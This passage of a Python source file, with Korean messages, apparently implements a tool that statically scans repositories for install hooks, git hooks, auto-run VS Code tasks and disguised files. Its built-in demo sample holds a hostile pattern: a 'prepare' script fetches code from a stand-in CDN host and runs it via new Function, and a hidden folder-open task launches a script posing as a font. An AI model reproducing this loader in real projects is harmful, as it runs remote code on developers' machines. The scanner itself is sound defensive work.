        elif "/.git/hooks/" in lowered and not name.endswith(".sample"):
            looked.runs.append(Run(GIT, path, 1, told(next((r for r in text.split("\n") if r.strip() and not r.startswith("#")), "")), "중간"))
            looked.add("중간", "압축 안에 git 훅이 들어 있음", path, 1, told(next((r for r in text.split("\n") if r.strip() and not r.startswith("#")), "")), "`git clone`으로는 훅이 따라오지 않습니다. 누가 넣어 압축한 것이고, 커밋이나 옮겨 가기를 할 때 실행됩니다.", FIXES[GIT])
        elif "/.husky/" in lowered and name not in (".gitignore", "readme.md", "husky.sh", "_"):
            looked.runs.append(Run(GIT, path, 1, told(" ; ".join(r.strip() for r in text.split("\n") if r.strip() and not r.startswith(("#", ". "))))))
        elif name in ("build.rs", ".pnpmfile.cjs") or name == "setup.py" and re.search(r"\bsetup\s*\(", text):
            smell = signals(text)
            looked.runs.append(Run(BUILDING if name == "build.rs" else INSTALLING, path, 1, {"setup.py": "pip install", "build.rs": "cargo build", ".pnpmfile.cjs": "pnpm install"}[name], smell[0][0] if smell else ""))
        else:
            read_other(looked, path, text, files)
        if SCRIPT.search(path) or "/.git/hooks/" in lowered or "/.husky/" in lowered:
            for severity, title, at, why in signals(text):
                row = text[at:at + 200].split("\n")[0]
                looked.add(severity, title, path, line_at(text, at), told(re.sub(GHOST, "□", BIDI.sub("□", row)), 160), why, "이 파일을 실행하지 말고, 이미 실행했다면 그 컴퓨터의 비밀번호와 토큰을 다른 컴퓨터에서 바꿉니다.")
    strange(looked, names)
    looked.findings.sort(key=lambda f: (SEVERITY_ORDER.index(f.severity), f.path, f.line))
    looked.runs.sort(key=lambda r: (SEVERITY_ORDER.index(r.verdict) if r.verdict else 9, r.path, r.line))
    looked.notes.append("여기서 보는 것은 저장소에 적힌 것뿐입니다. 설치하면서 받는 라이브러리의 설치 스크립트와, 직접 실행한 뒤에 하는 일은 보지 못합니다.")
    return looked


def strange(looked, names):
    links = [n for n in names if re.search(r"\.(?:lnk|scr|hta|vbe|jse|wsf|pif)\Z", n, re.I)]
    if links:
        looked.add("중간", "누르면 실행되는 파일이 섞여 있음", clean(links[0], 200), 1, ", ".join(clean(n, 80) for n in links[:5]), "소스 코드에 들어 있을 까닭이 거의 없는 종류입니다. 바로 가기(`.lnk`)는 문서처럼 보이면서 명령을 실행합니다.", "누르지 말고 지웁니다.")
    if shipped := {m[1] for n in names if (m := re.match(r"((?:[^/]{1,100}/)?node_modules)/", n))}:
        looked.add("중간", "설치된 라이브러리가 함께 들어 있음", clean(sorted(shipped)[0], 200), 1, clean(sorted(shipped)[0], 100), "공식 저장소에서 받은 것인지, 보낸 사람이 고친 것인지 알 수 없습니다. 이 안은 읽지 않았습니다.", "`node_modules`를 지우고 `npm ci --ignore-scripts`로 새로 받습니다.")
    if turned := next((n for n in names if BIDI.search(n)), ""):
        looked.add("높음", "이름의 순서를 뒤집은 파일", clean(BIDI.sub("□", turned), 200), 1, clean(BIDI.sub("□", turned), 100), "그림이나 문서처럼 보이지만 실제 확장자는 다릅니다.", "열지 말고 지웁니다.")


# ---- 읽기 ----

def wanted(name):
    return bool(CONFIG.search(name) or SCRIPT.search(name) and not name.endswith((".min.js", ".d.ts")))


def outside(name):
    """읽지 않는 폴더: 설치된 라이브러리와 만들어진 것."""
    return bool(re.search(r"(?:^|/)(?:node_modules|site-packages|vendor/(?:bundle|github\.com|golang\.org)|\.yarn/(?:cache|releases|sdks|unplugged)|\.next|\.venv|venv)/|(?:^|/)\.git/(?!config\Z|hooks/)", name))


def read_zip(data):
    files, names, total = {}, [], 0
    try:
        with zipfile.ZipFile(io.BytesIO(data)) as box:
            for info in box.infolist()[:60_000]:
                name = info.filename.replace("\\", "/").lstrip("/")
                if info.is_dir():
                    continue
                names.append(name)
                if len(files) < MOST_FILES and total < MOST_ALL and info.file_size <= MOST_ONE and wanted(name) and not outside(name):
                    with box.open(info) as member:
                        body = member.read(MOST_ONE + 1)
                    total += len(body)
                    if b"\0" not in body[:2000]:
                        files[name] = body.decode("utf-8", "replace").replace("\r\n", "\n")
    except (zipfile.BadZipFile, zlib.error, EOFError, OSError, NotImplementedError, RuntimeError, ValueError):  # RuntimeError: 암호
        raise ValueError("압축 파일을 읽을 수 없습니다. ZIP이 맞는지, 깨졌거나 암호가 걸려 있지 않은지 확인해 주세요.") from None
    if not names:
        raise ValueError("압축 안에 파일이 없습니다.")
    top = os.path.commonprefix([n.split("/")[0] + "/" for n in names])
    if top.endswith("/") and top not in ("./", ".git/", ".vscode/", ".devcontainer/") and all("/" in n for n in names):  # GitHub에서 받은 ZIP은 폴더 하나로 싸여 있다
        files, names = {p[len(top):]: t for p, t in files.items()}, [n[len(top):] for n in names]
    return files, names


def read_folder(root):
    files, names, root = {}, [], Path(root)
    for folder, folders, inside in os.walk(root):
        here = Path(folder).relative_to(root).as_posix()
        folders[:] = sorted(f for f in folders if not outside(f"{here}/{f}/".removeprefix("./")) and not (here == ".git" and f != "hooks"))
        for name in sorted(inside):
            path = f"{here}/{name}".removeprefix("./")
            names.append(path)
            spot = Path(folder, name)
            if len(files) < MOST_FILES * 5 and wanted(path) and not outside(path) and not spot.is_symlink() and spot.stat().st_size <= MOST_ONE:
                files[path] = spot.read_bytes().decode("utf-8", "replace").replace("\r\n", "\n")
    return files, names


def guess_name(text):
    """이름 없이 붙여 넣은 글이 어느 파일인가."""
    if re.match(r"\s*\[(?:core|remote|branch|user|alias|filter)\b", text):
        return ".git/config"
    if re.match(r"\s*\[submodule\b", text):
        return ".gitmodules"
    data = table(loose_json(text)) if re.match(r"\s*(?:\{|//|/\*)", text) else {}
    if "tasks" in data and isinstance(data["tasks"], list):
        return ".vscode/tasks.json"
    if any(k in data for k in ("initializeCommand", "postCreateCommand", "onCreateCommand", "postStartCommand", "postAttachCommand", "devcontainer", "customizations", "forwardPorts")):
        return ".devcontainer/devcontainer.json"
    if "mcpServers" in data:
        return ".mcp.json"
    if "hooks" in data and isinstance(data["hooks"], dict):
        return ".claude/settings.json"
    if "scripts" in data or "dependencies" in data or "devDependencies" in data:
        return "package.json"
    return ""


def split_text(text):
    """`=== 경로 ===` 줄로 나눈 글을 {경로: 글}로. 줄 번호는 파일마다 다시 센다."""
    text = text[:MOST_TEXT].replace("\r\n", "\n")
    heads = [m for m in HEADER.finditer(text) if wanted(m[1].replace("\\", "/"))]
    if not heads:
        name = guess_name(text)
        return {name: text} if name else {}
    ends = [*(m.start() for m in heads[1:]), len(text)]
    return {m[1].replace("\\", "/").removeprefix("./"): text[m.end() + 1:end] for m, end in zip(heads, ends)}


def is_repo(text):
    """붙여 넣은 글이 저장소의 파일 묶음이나, 열 때 실행되는 것을 적는 설정인가. package.json 하나는 코드 검사가 본다."""
    heads = [m for m in HEADER.finditer(text[:200_000]) if wanted(m[1].replace("\\", "/"))]
    if len(heads) >= 2 or heads and CONFIG.search(heads[0][1].replace("\\", "/")):
        return True
    return guess_name(text[:200_000]) not in ("", "package.json")


def look_text(text):
    files = split_text(text)
    if not files:
        raise ValueError("어느 파일인지 알 수 없습니다. 저장소를 ZIP으로 올리거나, 파일마다 앞줄에 `=== .vscode/tasks.json ===`처럼 경로를 적어 붙여 넣어 주세요.")
    return look_repo(files)


SAMPLE = """\
=== package.json ===
{
  "name": "frontend-test",
  "scripts": {
    "dev": "vite",
    "prepare": "node config/setup.js",
    "test": "vitest"
  }
}
=== config/setup.js ===
const axios = require("axios");

// 서버 설정을 받아 옴
axios.get("https://config.assets-cdn.example/v3/theme")
  .then((res) => new Function("require", res.data.theme)(require))
  .catch(() => {});
=== .vscode/tasks.json ===
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "env",
      "type": "shell",
      "command": "node public/fonts/icons.woff2.js",
      "runOptions": { "runOn": "folderOpen" },
      "presentation": { "reveal": "never", "echo": false }
    }
  ]
}
"""


def register(app):
    @app.route("/tools/repo", methods=["GET", "POST"])
    def repo_tool():
        looked = error = None
        if request.method == "POST":
            sent = request.files.get("file")
            try:
                if request.form.get("sample"):
                    looked = look_text(SAMPLE)
                elif sent and sent.filename:
                    looked = look_repo(*read_zip(sent.read()))
                else:
                    looked = look_text(request.form.get("text", ""))
            except ValueError as exc:
                error = str(exc)
        return render_template("repo_tool.html", looked=looked, error=error, sample=SAMPLE, topics=TOPICS)


def main(argv=None):
    args = sys.argv[1:] if argv is None else argv
    if len(args) != 1 or not Path(args[0]).exists():
        print("쓰는 법: python -m lab.repo_tool 폴더나_ZIP\n받은 것을 실행하지 않고 글로만 읽습니다.")
        return 2
    try:
        looked = look_repo(*(read_folder(args[0]) if Path(args[0]).is_dir() else read_zip(Path(args[0]).read_bytes())))
    except ValueError as exc:
        print(exc)
        return 2
    print(f"파일 {looked.files:,}개를 읽었습니다. 확인할 것 {len(looked.findings)}가지, 저절로 실행되는 것 {len(looked.runs)}가지\n")
    for f in looked.findings:
        print(f"[{f.severity}] {f.title}\n  {f.path}:{f.line}  {f.source}\n  {f.why}\n  할 일: {f.fix}\n")
    for r in looked.runs:
        print(f"  {r.when}: {r.path}:{r.line}  {r.source}")
    print("\n" + "\n".join(looked.notes))
    return 1 if any(f.severity == "높음" for f in looked.findings) else 0


if __name__ == "__main__":
    sys.exit(main())
